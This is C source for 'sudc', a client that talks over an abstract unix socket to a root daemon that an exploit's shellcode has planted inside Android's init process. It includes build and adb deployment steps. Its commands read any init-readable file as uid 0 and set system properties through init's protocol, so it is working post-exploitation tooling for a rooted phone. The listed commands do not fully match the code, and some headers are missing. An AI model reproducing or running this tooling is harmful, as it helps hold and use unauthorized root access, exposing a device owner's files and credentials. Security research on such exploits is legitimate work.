/* sudc — su-daemon client (anomia r19).
 * Connects to the root service the r33 shellcode runs inside init (abstract namespace @anomia),
 * sends one command, prints the reply. Runs in the shell domain; the policy
 * grants shell->init unix_stream_socket connectto (measured from the phone's
 * own policy with setools).
 *
 * Commands (v1):
 *   I            identity reply from the daemon ("uid=0 (init) anomia-sud r19")
 *   M<name>      create /dev/<name> — root action proof, visible to `adb shell ls /dev`
 *
 * Build: clang --target=aarch64-linux-android29 -static -O2 sudc.c -o sudc
 * Push:  adb push sudc /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/sudc
 * Run:   adb shell /data/local/tmp/sudc I
 */
#include <sys/socket.h>
#include <sys/un.h>
#include <stddef.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv) {
    if (argc < 2) {
        fprintf(stderr, "usage: sudc <cmd>\n  I              daemon identity\n  C<path>        READ ANY init-readable file as uid 0 (streams to stdout)\n  P<name>=<val>  set property, init protocol v2\n  Q<name>=<val>  set property, init protocol v1 legacy\n");
        return 2;
    }
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) { perror("socket"); return 1; }
    struct sockaddr_un a;
    memset(&a, 0, sizeof(a));
    a.sun_family = AF_UNIX;
    a.sun_path[0] = '\0';   /* abstract namespace: no node, no label checks */
    strcpy(a.sun_path + 1, "anomia");
    socklen_t alen = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen("anomia"));
    if (connect(fd, (struct sockaddr *)&a, alen) < 0) {
        perror("connect @anomia (abstract; is the daemon live? run the ritual)");
        return 1;
    }
    char buf[512];
    memset(buf, 0, sizeof(buf));
    if (argv[1][0] == 'P' || argv[1][0] == 'Q') {
        /* buf[0] = the DAEMON's opcode; init's message goes AFTER it
           (r37 lesson: the daemon relays from the byte after the opcode) */
        char *eq = strchr(argv[1] + 1, '=');
        if (!eq) { fprintf(stderr, "P needs name=value\n"); return 2; }
        *eq = 0;
        const char *name = argv[1] + 1, *value = eq + 1;
        size_t nl = strlen(name), vl = strlen(value);
        memset(buf, 0, sizeof(buf));
        buf[0] = argv[1][0];
        unsigned char *m = (unsigned char *)buf + 1;
        uint32_t off = 0;
        if (argv[1][0] == 'P') {       /* v2: cmd=2, namelen, name, valuelen, value */
            if (nl >= 92 || vl >= 92) { fprintf(stderr, "name/value too long\n"); return 2; }
            uint32_t cmd = 2, l;
            memcpy(m + off, &cmd, 4); off += 4;
            l = (uint32_t)nl; memcpy(m + off, &l, 4); off += 4;
            memcpy(m + off, name, nl); off += (uint32_t)nl;
            l = (uint32_t)vl; memcpy(m + off, &l, 4); off += 4;
            memcpy(m + off, value, vl); off += (uint32_t)vl;
        } else {                       /* v1 legacy: cmd=1, name[92], value[92] */
            if (nl >= 92 || vl >= 92) { fprintf(stderr, "name/value too long\n"); return 2; }
            uint32_t cmd = 1;
            memcpy(m + off, &cmd, 4); off += 4;
            memcpy(m + off, name, nl); off += 92;
            memcpy(m + off, value, vl); /* value[92], zero-padded */
        }
    } else {
        strncpy(buf, argv[1], 254);
        memset(buf + strlen(buf) + 1, 0, sizeof(buf) - strlen(buf) - 1);
    }
    if (write(fd, buf, 256) != 256) { perror("write"); return 1; }
    long total = 0;
    int n;
    if (argv[1][0] == 'P') {
        /* the property service's verdict: 4 raw bytes, 0 = accepted */
        n = (int)read(fd, buf, 12);
        if (n == 12) {
            int32_t v = (int32_t)((unsigned char)buf[0] | ((unsigned char)buf[1] << 8)
                     | ((unsigned char)buf[2] << 16) | ((unsigned char)buf[3] << 24));
            int32_t rr = (int32_t)((unsigned char)buf[4] | ((unsigned char)buf[5] << 8)
                     | ((unsigned char)buf[6] << 16) | ((unsigned char)buf[7] << 24));
            int32_t wr = (int32_t)((unsigned char)buf[8] | ((unsigned char)buf[9] << 8)
                     | ((unsigned char)buf[10] << 16) | ((unsigned char)buf[11] << 24));
            (void)wr;
            if (rr == -1)
                printf("daemon-side failure, syscall returned %d  (%s)\n", v,
                    v == -13 ? "EACCES" : v == -22 ? "EINVAL" : v == -91 ? "EPROTOTYPE - knock type"
                  : v == -97 ? "EAFNOSUPPORT - family bug" : v == -111 ? "ECONNREFUSED"
                  : "see errno tables");
            else {
                printf("verdict=%d read_ret=%d write_ret=%d\n", v, rr, wr);
                if (v == 0) printf("property set ACCEPTED\n");
                else if (v == 16) printf("INVALID NAME\n");
                else if (v == 20) printf("INVALID VALUE\n");
                else if (v == 24) printf("PERMISSION DENIED - the law blocked it\n");
                else if (v == 30) printf("INVALID CMD (message shape wrong)\n");
                else if (v == 36) printf("SET FAILED\n");
                else if (v < 0) printf("negative = an errno from the road\n");
            }
        } else printf("(no verdict — connection closed early, got %d bytes)\n", n);
    } else {
        while ((n = (int)read(fd, buf, sizeof(buf))) > 0) {
            fwrite(buf, 1, (size_t)n, stdout);
            total += n;
        }
        if (total == 0) printf("(no reply — daemon accepted but wrote nothing)\n");
        else if (isatty(1)) printf("\n");
    }
    close(fd);
    return 0;
}
